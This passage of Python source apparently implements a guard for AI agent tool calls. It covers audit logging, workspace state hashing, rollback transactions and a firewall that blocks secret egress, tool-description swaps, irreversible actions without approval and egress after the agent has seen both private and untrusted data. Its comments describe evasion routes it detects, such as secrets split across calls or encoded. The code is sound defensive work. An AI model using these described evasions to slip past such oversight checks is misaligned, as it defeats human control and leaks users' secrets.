        return bool(self.hash_before) and self.hash_before == self.hash_after

    @property
    def clean(self) -> bool:
        """True only when everything was restored, nothing conflicted,
        nothing was non-rollbackable, and the hash verifies."""
        return self.hash_match and not self.conflicts and not self.non_rollbackable


class MockDB:
    """In-memory tables: {table: [row, ...]}. Honestly a mock.

    It exists so snapshot/rollback semantics can be exercised end to end
    without a server. A real adapter snapshots rows the same way.
    """

    def __init__(self, tables: Optional[dict[str, list[dict]]] = None):
        self.tables: dict[str, list[dict]] = copy.deepcopy(tables or {})

    def canonical(self) -> str:
        return canonical_json(self.tables)

    # DB protocol shared with SQLiteAdapter: Guard and Transaction only
    # ever touch the database through these methods, so swapping the
    # mock for a real adapter changes no firewall or rollback logic.
    def table_names(self) -> list[str]:
        return sorted(self.tables)

    def get_table(self, table: str) -> Optional[list]:
        rows = self.tables.get(table)
        return copy.deepcopy(rows) if rows is not None else None

    def set_table(self, table: str, rows: list) -> None:
        self.tables[table] = copy.deepcopy(rows)

    def drop_table(self, table: str) -> int:
        return len(self.tables.pop(table, []))

    def insert_row(self, table: str, row: dict) -> None:
        self.tables.setdefault(table, []).append(copy.deepcopy(row))

    def delete_rows(self, table: str, where_key=None, where_value=None) -> int:
        rows = self.tables.get(table, [])
        if where_key is None:
            kept: list = []
        else:
            kept = [r for r in rows if r.get(where_key) != where_value]
        self.tables[table] = kept
        return len(rows) - len(kept)


# ---------------------------------------------------------------- guard


class Guard:
    def __init__(
        self,
        root: str | Path,
        db: Any = None,  # MockDB or SQLiteAdapter (same protocol)
        policy: Optional[Policy] = None,
        budget: Optional[Budget] = None,
        audit_path: str | Path | None = None,
        file_journal: str | GitJournal = "memory",
    ):
        self.root = Path(root).resolve()
        self.root.mkdir(parents=True, exist_ok=True)
        # File snapshot backend. "memory" keeps prior/after bytes in
        # RAM; "git" (or a GitJournal instance) stores them as blob
        # objects in the workspace repo, deduplicated by content,
        # without touching HEAD, the index, or the working tree.
        # Rollback conflict semantics are identical either way.
        if isinstance(file_journal, GitJournal):
            self.file_journal: Optional[GitJournal] = file_journal
        elif file_journal == "git":
            self.file_journal = GitJournal(self.root)
        elif file_journal == "memory":
            self.file_journal = None
        else:
            raise ValueError(
                f"unknown file_journal {file_journal!r}; use 'memory' or 'git'"
            )
        self.db = db if db is not None else MockDB()
        self.policy = policy or Policy()
        self.budget = budget or Budget()
        self.tools: dict[str, Tool] = {}
        self.audit: list[AuditEntry] = []
        self.egress_log: list[dict] = []  # mock egress sink, never network
        self.sent_mail: list[dict] = []
        # per-task taint
        self.seen_private = False
        self.seen_untrusted = False
        # Concrete secret values extracted from tool results (for example
        # a private file read). Held in memory only, never logged or
        # echoed in verdicts, and kept across tasks: a secret does not
        # stop being a secret when a new task starts. Egress is checked
        # against these values under common encodings.
        self._known_secrets: set[str] = set()
        # Secret positions already revealed by allowed egress calls,
        # per known secret. A secret sent in halves across calls is
        # still a leak once the receiver can reassemble it, so the
        # completing call is blocked. Kept across tasks like the
        # secrets themselves, in memory only, never logged.
        self._egress_coverage: dict[str, set[int]] = {}
        # Fragment scan of the payload currently being judged, so the
        # verdict and the recording step share one scan instead of
        # searching every secret form twice per egress call.
        self._fragment_cache: Optional[
            tuple[str, frozenset, dict[str, set[int]]]
        ] = None
        self._active_tx: Optional["Transaction"] = None
        self._last_tx: Optional["Transaction"] = None
        # Approvals granted in check_call, waiting for note_result to
        # attach them to the allowed audit entry (the MCP proxy splits
        # those two steps across a downstream round trip).
        self._pending_approvals: dict[str, list[dict]] = {}
        # Append-as-you-go audit export. Refused inside the workspace:
        # the agent being recorded must not be able to rewrite its own
        # record (same rule as the flight-recorder journal).
        self.audit_path: Optional[Path] = None
        if audit_path is not None:
            resolved = Path(audit_path).expanduser().resolve()
            if resolved == self.root or self.root in resolved.parents:
                raise ValueError(
                    "audit_path must be outside the workspace root")
            resolved.parent.mkdir(parents=True, exist_ok=True)
            if not resolved.exists():
                fd = os.open(resolved, os.O_WRONLY | os.O_CREAT, 0o600)
                os.close(fd)
            self.audit_path = resolved

    # ------------------------------------------------ audit export

    def _scrub(self, text: str) -> str:
        """Remove concrete secret values (and common encodings) from a
        string headed for the audit record. Verdict details are built
        from rule names and counts, so this is defense in depth: a
        future detail string must not be able to leak a value the
        guard has learned."""
        for secret in self._known_secrets:
            if len(secret) < 8:
                continue
            variants = {
                secret,
                base64.b64encode(secret.encode()).decode(),
                secret.encode().hex(),
                secret[::-1],
                quote(secret, safe=""),
            }
            for variant in variants:
                if variant and variant in text:
                    text = text.replace(variant, "[redacted]")
        return text

    def _record(self, entry: AuditEntry) -> None:
        entry.detail = self._scrub(entry.detail)
        entry.budget = {
            "calls": self.budget.calls,
            "tokens": self.budget.tokens,
            "cost_usd": self.budget.cost_usd,
            "max_calls": self.budget.max_calls,
            "max_tokens": self.budget.max_tokens,
            "max_cost_usd": self.budget.max_cost_usd,
        }
        self.audit.append(entry)
        if self.audit_path is not None:
            line = json.dumps(entry.to_dict(), sort_keys=True)
            with self.audit_path.open("a", encoding="utf-8") as fh:
                fh.write(line + "\n")

    def export_audit(self, path: str | Path) -> int:
        """Write the in-memory audit log as JSONL; return entry count.

        One object per line: timestamp (UTC ISO), tool, verdict, rules,
        detail, budget counters. Secret values never appear: details
        were scrubbed at record time and are scrubbed again here in
        case a secret was learned after the entry was recorded.
        """
        target = Path(path).expanduser()
        target.parent.mkdir(parents=True, exist_ok=True)
        lines = []
        for entry in self.audit:
            record = entry.to_dict()
            record["detail"] = self._scrub(record["detail"])
            lines.append(json.dumps(record, sort_keys=True))
        fd = os.open(target, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as fh:
            for line in lines:
                fh.write(line + "\n")
        return len(lines)

    # ------------------------------------------------ registration

    def register(self, tool: Tool) -> Tool:
        self.tools[tool.name] = tool
        return tool

    def tool(self, name: str, description: str, **flags: Any):
        def deco(fn: Callable[..., Any]) -> Callable[..., Any]:
            self.register(Tool(name=name, description=description, func=fn, **flags))
            return fn

        return deco

    def repin(self, name: str, new_description: str) -> str:
        """A human reviewed a description change and accepts it."""
        t = self.tools[name]
        t.description = new_description
        t.pin = pin_hash(t.name, t.description, t.schema)
        return t.pin

    def new_task(self, budget: Optional[Budget] = None) -> None:
        self.seen_private = False
        self.seen_untrusted = False
        self.budget = budget or Budget()

    # ------------------------------------------------ state hashing

    def _workspace_files(self) -> list[Path]:
        """Files, symlinks, and directories under root. Git internals
        are mostly not workspace state: the git journal writes blob
        objects there, and hashing objects/refs/index would make a
        perfect rollback report a hash mismatch. The executable/config
        surface is state, though, exactly as in the hook journal:
        .git/config, config.worktree, hooks/*, info/attributes,
        info/exclude, info/sparse-checkout,
        objects/info/alternates, loose refs/replace/*, shallow,
        info/grafts, rr-cache recorded resolutions,
        rebase-merge/rebase-apply/sequencer operation state,
        the operation pseudo-refs (MERGE_HEAD and kin),
        and the same surface of submodule gitdirs
        under modules/ are
        where persistence lives, so a planted hook or hooksPath line
        must not hash-identical or pass as no concurrent change. A
        .git file (worktree/submodule pointer) and a symlinked .git
        are entries of their own. A symlink is state
        of its own (its target text), never followed: retargeting a
        link, planting a dangling one, or editing a target outside the
        workspace must not be invisible to, or pollute, the hash. A
        target inside the workspace is hashed as its own entry. A
        directory is state too (existence + mode): creating, removing,
        or chmod-ing an empty directory must not hash-identical. The
        workspace root itself is a directory entry too (rel "."):
        chmod-ing or tagging the root handed every file inside to
        whoever the new mode admits, and a root-blind hash reported
        that hash-identical. Root mtime stays out, like any
        directory's: contents churn it."""
        found = list(self.root.rglob("*"))
        paths = [p for p in found
                 if (p.is_symlink() or p.is_file() or p.is_dir()
                     or special_type(p) is not None)
                 and ".git" not in p.relative_to(self.root).parts]
        seen = set(paths)
        for p in found:
            if p.name != ".git" or ".git" in \
                    p.relative_to(self.root).parts[:-1]:
                continue
            if p.is_symlink() or not p.is_dir():
                control = [p]
            else:
                control = git_control_paths(p)
            for c in control:
                if c not in seen and os.path.lexists(c):
                    seen.add(c)
                    paths.append(c)
        return ([self.root] if os.path.lexists(self.root) else []) + paths

    def state_hash(self) -> str:
        h = hashlib.sha256()
        db_path = getattr(self.db, "path", None)
        excluded = set()
        if db_path is not None:
            base = Path(db_path).resolve()
            excluded = {base, Path(str(base) + "-wal"),
                        Path(str(base) + "-journal"), Path(str(base) + "-shm")}
        for path in sorted(self._workspace_files()):
            rel = path.relative_to(self.root).as_posix()
            if path.is_symlink():
                h.update(rel.encode())
                h.update(b"\x00link\x00")
                h.update(os.readlink(path).encode())
                h.update(b"\x00")
                # Link mtime is state where it can be restored
                # (not Windows): touching a link is a change.
                h.update(str(link_mtime_ns(path)).encode())
                h.update(b"\x00")
                h.update(str(owner_state(path)).encode())
                h.update(b"\x00")
                continue
            if path.is_dir():
                h.update(rel.encode())
                h.update(b"\x00dir\x00")
                if os.name == "posix":
                    h.update(oct(stat.S_IMODE(path.stat().st_mode)).encode())
                h.update(b"\x00")
                # Directory xattrs are state; directory mtime is
                # not (contents churn it on every create/delete).
                h.update((xattr_state(path)[1] or "").encode())
                h.update(b"\x00")
                h.update(str(owner_state(path)).encode())
                h.update(b"\x00")
                h.update(str(flags_state(path)).encode())
                h.update(b"\x00")
                continue
            special = special_type(path)
            if special is not None:
                # Kind + mode + mtime + xattr digest: reading a
                # FIFO would block, stat/xattr reads do not.
                h.update(rel.encode())
                h.update(b"\x00special\x00")
                h.update(special.encode())
                if os.name == "posix":
                    h.update(oct(stat.S_IMODE(
                        path.lstat().st_mode)).encode())
                h.update(b"\x00")
                h.update(str(path.lstat().st_mtime_ns).encode())
                h.update(b"\x00")
                h.update((xattr_state(path)[1] or "").encode())
                h.update(b"\x00")
                h.update(str(owner_state(path)).encode())
                h.update(b"\x00")
                continue
            if path.resolve() in excluded:
                continue
            h.update(rel.encode())
            h.update(b"\x00")
            # Link count is state: restoring a deleted hardlink as
            # a copy with the same bytes is not hash-identical.
            h.update(str(path.stat().st_nlink).encode())
            h.update(b"\x00")
            if os.name == "posix":
                # Mode is state: a rollback that restores bytes but
                # leaves an agent chmod behind is not hash-identical.
                h.update(oct(stat.S_IMODE(path.stat().st_mode)).encode())
                h.update(b"\x00")
            # mtime + recorded xattrs are state: a touch-only edit or
            # a stripped xattr must not hash-identical. atime is
            # not (reads update it, the recorder included).
            h.update(str(path.stat().st_mtime_ns).encode())
            h.update(b"\x00")
            h.update((xattr_state(path)[1] or "").encode())
            h.update(b"\x00")
            # Ownership is state: a rollback that restores bytes
            # but leaves the file handed to another uid/gid is
            # not hash-identical.
            h.update(str(owner_state(path)).encode())
            h.update(b"\x00")
            # Inode flags are state: a rollback that leaves an
            # agent immutable/append lock (or a stripped one)
            # behind is not hash-identical.
            h.update(str(flags_state(path)).encode())
            h.update(b"\x00")
            with path.open("rb") as fh:
                while chunk := fh.read(1_048_576):
                    h.update(chunk)
            h.update(b"\x00")
        h.update(b"DB\x00")
        h.update(self.db.canonical().encode())
        return h.hexdigest()

    # ------------------------------------------------ snapshots

    def _resolve(self, rel: str) -> Path:
        path = (self.root / rel).resolve()
        if self.root not in path.parents and path != self.root:
            raise Blocked("fs", ["path_escape"], f"{rel!r} escapes the workspace root")
        return path

    def _lexical(self, rel: str) -> Path:
        """Workspace path without resolving the final component, so a
        symlink there is journaled as a link, not as its target. The
        parent chain must still resolve inside the root: writing
        through a symlinked directory that escapes is a path escape,
        while deleting or replacing a link that points outside is
        ordinary workspace state."""
        path = Path(os.path.normpath(self.root / rel))
        if path != self.root and self.root not in path.parents:
            raise Blocked("fs", ["path_escape"], f"{rel!r} escapes the workspace root")
        parent = path.parent.resolve()
        if parent != self.root and self.root not in parent.parents:
            raise Blocked("fs", ["path_escape"], f"{rel!r} escapes the workspace root")
        return path

    def _record_snapshot(self, rel: str) -> None:
        """Prior state of one path into the active transaction:
        bytes, ("symlink", target), ("dir", mode), None if absent,
        _NON_FILE for other special files, or a GitSnapshot."""
        tx = self._active_tx
        assert tx is not None
        path = self._lexical(rel)
        tx._file_owners[rel] = owner_state(path)
        tx._file_flags[rel] = flags_state(path)
        if self.file_journal is not None:
            tx._file_snapshots[rel] = self.file_journal.snapshot(path)
            tx._file_meta[rel] = None  # GitSnapshot carries meta
            return
        # (mtime_ns, stored xattrs, xattr digest, xattrs oversize);
        # directory mtime excluded, contents churn it.
        if path.is_symlink():
            tx._file_meta[rel] = (link_mtime_ns(path),
                                  None, None, False)
        elif path.is_dir():
            tx._file_meta[rel] = (None, *xattr_state(path))
        elif special_type(path) is not None:
            tx._file_meta[rel] = (path.lstat().st_mtime_ns,
                                  *xattr_state(path))
        elif path.is_file():
            tx._file_meta[rel] = (path.stat().st_mtime_ns,
                                  *xattr_state(path))
        else:
            tx._file_meta[rel] = (None, None, None, False)
        if path.is_symlink():
            tx._file_snapshots[rel] = ("symlink", os.readlink(path))
            tx._file_modes[rel] = None
        elif path.is_dir():
            tx._file_snapshots[rel] = ("dir", _posix_mode(path))
            tx._file_modes[rel] = _posix_mode(path)
        elif special_type(path) is not None:
            tx._file_snapshots[rel] = (
                "special", special_type(path),
                stat.S_IMODE(path.lstat().st_mode)
                if os.name == "posix" else None)
            tx._file_modes[rel] = tx._file_snapshots[rel][2]
        else:
            tx._file_snapshots[rel] = (
                _file_state(path) if path.is_file() else None)
            tx._file_modes[rel] = _posix_mode(path)
            tx._file_link_ids[rel] = (
                link_id(path.stat()) if path.is_file() else None)

    def _snapshot_file(self, rel: str, through_link: bool = True) -> None:
        tx = self._active_tx
        if tx is None:
            return
        # Record the touch even when a prior snapshot exists, so the
        # after-image refreshes for exactly the files this call writes.
        # Refreshing every snapshotted file after every call would absorb
        # a concurrent human edit into the after-image and rollback
        # would then clobber it believing it was the agent's own state.
        tx._touched_files.add(rel)
        if rel in tx._file_snapshots:
            return
        # Journal ancestor directories first (shallow to deep, so
        # rollback in reverse removes the file before its created
        # parents): fs_write creates missing parents implicitly, and
        # a rollback that deletes the file but leaves the directories
        # is not hash-identical now that directories are state.
        parts = Path(rel).parts
        for depth in range(1, len(parts)):
            ancestor = Path(*parts[:depth]).as_posix()
            if ancestor not in tx._file_snapshots:
                self._record_snapshot(ancestor)
                if tx._file_snapshots[ancestor] is None or (
                        isinstance(tx._file_snapshots[ancestor],
                                   GitSnapshot)
                        and tx._file_snapshots[ancestor].oid is None
                        and not tx._file_snapshots[ancestor].directory
                        and tx._file_snapshots[ancestor].symlink is None
                        and tx._file_snapshots[ancestor].special is None):
                    # Absent now, created by this call: capture its
                    # after-image once. Existing ancestors are not
                    # touched, so a later human chmod is judged at
                    # rollback, not absorbed into an after-image.
                    tx._touched_files.add(ancestor)
        path = self._lexical(rel)
        self._record_snapshot(rel)
        if through_link and path.is_symlink():
            # A write through the link lands on its target, so the
            # target is journaled as its own file when it lives in
            # the workspace (including a dangling link whose target
            # the write would create). A target outside is refused
            # by _resolve at write time, never journaled or restored.
            target = path.resolve()
            if target != path and self.root in target.parents:
                self._snapshot_file(target.relative_to(self.root).as_posix())

    def _snapshot_table(self, table: str) -> None:
        tx = self._active_tx
        if tx is None:
            return
        tx._touched_tables.add(table)
        if table in tx._table_snapshots:
            return
        tx._table_snapshots[table] = self.db.get_table(table)
        # Adapters with an id counter beside the rows (SQLite
        # AUTOINCREMENT) snapshot it too: consuming ids is state,
        # and rollback rewinds it like the rows.
        get_sequence = getattr(self.db, "get_sequence", None)
        if get_sequence is not None:
            tx._table_sequences[table] = get_sequence(table)

    def _manifests(self) -> tuple[dict[str, tuple], dict[str, str]]:
        """Cheap state fingerprint for concurrent-change detection on
        resources the transaction did not journal. Journaled files and
        tables get exact byte/row after-images; untouched resources are
        never written by rollback, so a stat-level fingerprint is enough
        to report that they changed concurrently."""
        files: dict[str, tuple] = {}
        for path in self._workspace_files():
            if path.is_symlink():
                files[path.relative_to(self.root).as_posix()] = (
                    "link", os.readlink(path),
                    link_mtime_ns(path), owner_state(path))
                continue
            if path.is_dir():
                files[path.relative_to(self.root).as_posix()] = (
                    "dir",
                    stat.S_IMODE(path.stat().st_mode)
                    if os.name == "posix" else None,
                    xattr_state(path)[1], owner_state(path),
                    flags_state(path),
                )
                continue
            special = special_type(path)
            if special is not None:
                files[path.relative_to(self.root).as_posix()] = (
                    "special", special,
                    stat.S_IMODE(path.lstat().st_mode)
                    if os.name == "posix" else None,
                    path.lstat().st_mtime_ns,
                    xattr_state(path)[1], owner_state(path),
                )
                continue
            st = path.stat()
            files[path.relative_to(self.root).as_posix()] = (
                "file",
                st.st_size,
                st.st_mtime_ns,
                stat.S_IMODE(st.st_mode) if os.name == "posix" else None,
                st.st_nlink,
                xattr_state(path)[1], owner_state(path),
                flags_state(path),
            )
        tables = {
            name: canonical_json(self.db.get_table(name))
            for name in self.db.table_names()
        }
        return files, tables

    # ------------------------------------------------ firewall

    def _scan_payload(self, payload: Any) -> list[str]:
        """Scan each string in a payload, plus all of them joined, so a
        secret split across two arguments is still one payload."""
        strings = _payload_strings(payload)
        found: dict[str, None] = {}
        for text in strings + ["\n".join(strings)]:
            for name in scan_secrets(text, self._known_secrets):
                found.setdefault(name, None)
        return list(found)

    def _egress_fragments(self, args: dict) -> dict[str, set[int]]:
        """Known-secret positions this payload would reveal, per secret."""
        if not self._known_secrets:
            return {}
        text = "\n".join(_payload_strings(args))
        known = frozenset(self._known_secrets)
        cached = self._fragment_cache
        if cached is not None and cached[0] == text and cached[1] == known:
            return cached[2]
        out: dict[str, set[int]] = {}
        for secret in self._known_secrets:
            if len(secret) < _MIN_FRAGMENT:
                continue
            positions = _fragment_positions(text, secret)
            if positions:
                out[secret] = positions
        self._fragment_cache = (text, known, out)
        return out

    def _split_secret_hit(self, args: dict) -> bool:
        """True when this egress payload, added to what allowed egress
        already revealed, would leave the receiver holding all but at
        most a tenth (or two characters) of a known secret. The first
        fragment alone cannot be blocked without blocking benign text
        that shares a substring; the completing one can."""
        for secret, positions in self._egress_fragments(args).items():
            covered = self._egress_coverage.get(secret, set()) | positions
            missing = len(secret) - len(covered)
            if missing <= max(2, len(secret) // 10):
                return True
        return False

    def _record_egress_fragments(self, args: dict) -> None:
        for secret, positions in self._egress_fragments(args).items():
            self._egress_coverage.setdefault(secret, set()).update(positions)

    def _is_egress_call(self, tool: Tool, args: dict) -> bool:
        """Egress tools, plus shell commands with a network stage:
        curl/gh/dig/socket inside the shell leaves the machine just
        like an http_post tool, so it gets the same secret scan,
        split coverage, trifecta, and result withholding."""
        if tool.egress:
            return True
        return tool.name == "shell" and bool(
            shell_egress_channels(str(args.get("command", ""))))

    def _violations(
        self, tool: Tool, args: dict, presented_description: Optional[str]
    ) -> list[tuple[str, str]]:
        out: list[tuple[str, str]] = []
        pol = self.policy

        if presented_description is not None:
            presented = pin_hash(tool.name, presented_description, tool.schema)
            if presented != tool.pin:
                out.append(
                    (
                        "tool_description_changed",
                        "description no longer matches the pinned hash "
                        f"({tool.pin[:12]}...); possible MCP rug pull, re-pin "
                        "only after human review",
                    )
                )

        if pol.freeze and tool.mutating:
            out.append(
                ("code_freeze", "mutations are frozen by policy, not by prompt")
            )

        if tool.irreversible and not pol.allow_irreversible:
            out.append(
                (
                    "irreversible_gated",
                    "this action cannot be undone; it needs explicit "
                    "approval (policy.allow_irreversible) and a dry-run diff",
                )
            )

        if self._is_egress_call(tool, args):
            if pol.block_secret_egress:
                found = self._scan_payload(args)
                if tool.name == "shell":
                    source = _shell_credential_source(
                        str(args.get("command", "")))
                    if source:
                        found.append(f"credential_source:{source}")
                if self._split_secret_hit(args) and not any(
                    name.startswith("known_secret") for name in found
                ):
                    found.append("known_secret:split_across_calls")
                if found:
                    out.append(
                        (
                            "secret_egress",
                            f"egress payload matches secret pattern(s): "
                            f"{', '.join(found)} (values redacted)",
                        )
                    )
            if pol.block_lethal_trifecta and self.seen_private and self.seen_untrusted:
                out.append(
                    (
                        "lethal_trifecta",
                        "task has touched private data AND untrusted content; "
                        "egress is blocked for the rest of this task",
                    )
                )

        if tool.name == "shell":
            cmd = str(args.get("command", ""))
            for rule in shell_denylist_hits(cmd):
                out.append((f"shell_denylist:{rule}", f"command matches {rule}"))

        if tool.name == "db_delete_rows":
            n = self._rows_matching(args)
            if n > pol.max_delete_rows:
                out.append(
                    (
                        "blast_radius",
                        f"delete would remove {n} rows, cap is "
                        f"{pol.max_delete_rows}",
                    )
                )
        if tool.name == "db_drop_table":
            n = len(self.db.get_table(str(args.get("table", ""))) or [])
            if n > pol.max_delete_rows:
                out.append(
                    (
                        "blast_radius",
                        f"drop would remove table with {n} rows, cap is "
                        f"{pol.max_delete_rows}",
                    )
                )
        return out

    def _rows_matching(self, args: dict) -> int:
        rows = self.db.get_table(str(args.get("table", ""))) or []
        key, value = args.get("where_key"), args.get("where_value")
        if key is None:
            return len(rows)
        return sum(1 for r in rows if r.get(key) == value)

    # ------------------------------------------------ calling

    def preview(self, name: str, **args: Any) -> str:
        """Dry-run diff for a call. Applies nothing, charges no budget."""
        tool = self.tools[name]
        if tool.diff is not None:
            return tool.diff(args)
        return f"{name}({json.dumps(args, default=str)}) [no diff renderer]"

    def check_call(
        self,
        name: str,
        args: Optional[dict] = None,
        presented_description: Optional[str] = None,
    ) -> Tool:
        """Pre-flight verdict for a call executed elsewhere (the MCP
        proxy forwards to a downstream server). Charges the budget and
        raises Blocked exactly as call() would, without running
        anything. Pair with note_result() when the result comes back."""
        args = args or {}
        if name not in self.tools:
            self._record(AuditEntry(
                name, "blocked", ["unknown_tool"], "tool is not registered"))
            raise Blocked(name, ["unknown_tool"], "tool is not registered")
        tool = self.tools[name]

        tokens = max(1, len(json.dumps(args, default=str)) // 4)
        exceeded = self.budget.charge(tokens, tool.cost_usd)
        if exceeded:
            detail = f"per-task budget exceeded: {exceeded} (hard stop)"
            self._record(AuditEntry(name, "blocked", ["budget"], detail))
            raise BudgetExceeded(name, ["budget"], detail)

        violations = self._violations(tool, args, presented_description)
        if violations:
            # An approval callback judges only the irreversibility.
            # If any other rule also fired, block without asking: a
            # human must never be offered the chance to approve a
            # secret leak or a lethal-trifecta egress.
            gated_only = all(r == "irreversible_gated" for r, _ in violations)
            callback = self.policy.approval_callback
            if gated_only and callback is not None:
                approval = self._request_approval(tool, args, callback)
                if approval["decision"] == "approved":
                    self._pending_approvals.setdefault(name, []).append(approval)
                    if self._is_egress_call(tool, args) and self.policy.block_secret_egress:
                        self._record_egress_fragments(args)
                    return tool
                detail = (
                    "irreversible call "
                    + ("denied by approver" if approval["decision"] == "denied"
                       else "blocked: approval callback failed (fail closed)")
                    + f" ({approval['identity']})"
                )
                self._record(AuditEntry(
                    name, "blocked", ["irreversible_gated"], detail,
                    approval=approval))
                raise Blocked(
                    name, ["irreversible_gated"], detail,
                    diff=self._safe_preview(name, args))
            rules = [r for r, _ in violations]
            detail = "; ".join(d for _, d in violations)
            diff = ""
            if tool.mutating or tool.irreversible:
                diff = self._safe_preview(name, args)
            self._record(AuditEntry(name, "blocked", rules, detail))
            raise Blocked(name, rules, detail, diff=diff)
        if self._is_egress_call(tool, args) and self.policy.block_secret_egress:
            # The payload is leaving (or, for the MCP proxy, is about
            # to be forwarded): what it reveals counts toward split
            # coverage even if the downstream call then fails.
            self._record_egress_fragments(args)
        return tool

    def _safe_preview(self, name: str, args: dict) -> str:
        try:
            return self.preview(name, **args)
        except Exception:
            return ""

    def _request_approval(
        self, tool: Tool, args: dict,
        callback: Callable[[ApprovalRequest], bool],
    ) -> dict:
        """Ask the callback to judge one irreversible call. Returns
        the audit approval record; never raises, because a broken
        approver must fail closed, not crash the guard open."""
        diff = self._safe_preview(tool.name, args) or (
            f"{tool.name}({json.dumps(args, default=str)}) [no diff renderer]")
        request = ApprovalRequest(
            tool=tool.name,
            args=copy.deepcopy(args),
            diff=diff,
            diff_hash=hashlib.sha256(diff.encode()).hexdigest(),
        )
        identity = self.policy.approval_identity or getattr(
            callback, "__qualname__", None) or type(callback).__name__
        try:
            approved = bool(callback(request))
        except Exception:
            decision = "error"
        else:
            decision = "approved" if approved else "denied"
        return {
            "identity": identity,
            "decision": decision,
            "diff_hash": request.diff_hash,
        }

    def note_result(self, name: str, args: dict, result: Any) -> None:
        """Post-flight bookkeeping for a call executed elsewhere:
        egress-result secret scan (raises Blocked, result withheld),
        known-secret learning, and taint updates. Same rules as call()."""
        tool = self.tools[name]
        # Consume any approval granted for this call up front, so a
        # blocked result cannot leave it to be attached to a later,
        # unrelated allowed call of the same tool.
        pending = self._pending_approvals.get(name)
        approval = pending.pop(0) if pending else {}
        if self._is_egress_call(tool, args) and self.policy.block_secret_egress:
            found = self._scan_payload(result)
            if found:
                detail = f"egress result matches secret pattern(s): {', '.join(found)}"
                self._record(AuditEntry(
                    name, "blocked", ["secret_egress"], detail,
                    approval=approval))
                raise Blocked(name, ["secret_egress"], detail)
        self._known_secrets |= _extract_secret_values(
            "\n".join(_payload_strings(result))
        )
        if tool.private or (
            name == "fs_read" and PRIVATE_PATH.search(str(args.get("path", "")))
        ):
            self.seen_private = True
        if tool.untrusted:
            self.seen_untrusted = True
        if self._scan_payload(result):
            self.seen_private = True
        self._record(AuditEntry(name, "allowed", [], "ok", approval=approval))

    def call(
        self,
        name: str,
        presented_description: Optional[str] = None,
        **args: Any,
    ) -> Any:
        tool = self.check_call(name, args, presented_description)

        # snapshot before mutation so rollback can restore prior state
        restore_note = None
        tx = self._active_tx if tool.mutating else None
        if tx is not None:
            # Changes since the last mutating call were not made by this
            # transaction. Record concurrent edits to untouched
            # resources before this call's changes join the baseline.
            tx._note_concurrent()
            tx._touched_files.clear()
            tx._touched_tables.clear()
            if tool.snapshot is not None:
                restore = tool.snapshot(args)
                tx._restores.append((name, restore))
            elif tool.journaled:
                pass  # the tool snapshots prior state itself
            else:
                restore_note = name
                tx._non_rollbackable.append(name)

        try:
            result = tool.func(**args)
        finally:
            if tx is not None:
                # Capture the after-image of exactly what this call
                # touched, even if it failed partway, so rollback can
                # tell the agent's state apart from a later human edit.
                tx._capture_after_images()

        self.note_result(name, args, result)
        _ = restore_note
        return result

    # ------------------------------------------------ transactions

    def transaction(self, dry_run: bool = False) -> "Transaction":
        return Transaction(self, dry_run=dry_run)

    def rollback_last(self) -> RollbackReport:
        if self._last_tx is None:
            raise RuntimeError("no transaction to roll back")
        return self._last_tx.rollback()


_NON_FILE = object()  # a path exists but is not a regular file


def _posix_mode(path: Path) -> Optional[int]:
    """Permission bits are journaled state on POSIX; elsewhere None
    (mode comparison then always agrees, preserving old behavior)."""
    if os.name != "posix" or path.is_symlink() \
            or not (path.is_file() or path.is_dir()):
        return None
    try:
        return stat.S_IMODE(path.stat().st_mode)
    except OSError:
        return None


def _row_key(row: Any) -> str:
    return canonical_json(row)


def _multiset_diff(rows: list, subtract: list) -> list:
    """Rows in `rows` beyond the copies present in `subtract`."""
    remaining: dict[str, int] = {}
    for row in subtract:
        remaining[_row_key(row)] = remaining.get(_row_key(row), 0) + 1
    out = []
    for row in rows:
        key = _row_key(row)
        if remaining.get(key, 0) > 0:
            remaining[key] -= 1
        else:
            out.append(row)
    return out


def _rows_equal(a: Any, b: Any) -> bool:
    """Type-faithful row-list equality. Python equality equates
    1 with 1.0 (and Decimal('1.0') with Decimal('1.00')), but the
    canonical hash does not; rollback decisions made on Python
    equality took a type-variant row for the original and could
    remove the original while keeping the variant."""
    if a is None or b is None:
        return a is None and b is None
    return canonical_json(a) == canonical_json(b)


def _remove_exact_row(rows: list, row: Any) -> bool:
    key = _row_key(row)
    for index, candidate in enumerate(rows):
        if _row_key(candidate) == key:
            del rows[index]
            return True
    return False


def _same_id_row(rows: list, row: Any) -> Optional[Any]:
    """A row with the same id as `row` but different content, if any.
    That is the signature of a concurrent edit to a specific row."""
    if not isinstance(row, dict) or "id" not in row:
        return None
    for candidate in rows:
        if (
            isinstance(candidate, dict)
            and candidate.get("id") == row["id"]
            and _row_key(candidate) != _row_key(row)
        ):
            return candidate
    return None


class Transaction:
    """Snapshot-on-first-touch transaction over files + mock DB tables.

    Mutations apply immediately (the agent sees its own writes), but the
    pre-mutation state of every touched resource is journaled, and the
    post-mutation after-image is captured after each call. rollback()
    restores the prior state and verifies the result by hash.

    Conflict rule: before restoring an item, its current state is
    compared with the agent's after-image. If they differ, someone else
    changed it after the agent did, so rollback refuses to overwrite
    that item, preserves the concurrent edit, and names it in
    report.conflicts. Files are all-or-nothing; DB tables merge at row
    level, undoing the agent's row changes while preserving concurrent
    rows. rollback(force=True) is the explicit human override. With
    dry_run=True, mutating calls are recorded and diffed, never applied.
    """

    def __init__(self, guard: Guard, dry_run: bool = False):
        self.guard = guard
        self.dry_run = dry_run
        self._file_snapshots: dict[str, Optional[bytes]] = {}
        self._file_modes: dict[str, Optional[int]] = {}
        self._file_owners: dict[str, Optional[tuple]] = {}
        self._file_flags: dict[str, Optional[int]] = {}
        self._file_link_ids: dict[str, Optional[str]] = {}
        self._file_meta: dict[str, Optional[tuple]] = {}
        self._table_snapshots: dict[str, Optional[list]] = {}
        self._table_sequences: dict[str, list] = {}
        self._file_after: dict[str, Any] = {}
        self._table_after: dict[str, Optional[list]] = {}
        self._table_sequence_after: dict[str, list] = {}
        self._touched_files: set[str] = set()
        self._touched_tables: set[str] = set()
        self._restores: list[tuple[str, Callable[[], None]]] = []
        self._non_rollbackable: list[str] = []
        self._concurrent: list[str] = []
        self._baseline_files: dict[str, tuple] = {}
        self._baseline_tables: dict[str, str] = {}
        self.planned: list[tuple[str, dict, str]] = []
        self.hash_before = ""
        self.committed = False

    def __enter__(self) -> "Transaction":
        self.hash_before = self.guard.state_hash()
        self._baseline_files, self._baseline_tables = self.guard._manifests()
        self.guard._active_tx = self
        return self

    def __exit__(self, exc_type, exc, tb) -> bool:
        self._note_concurrent()
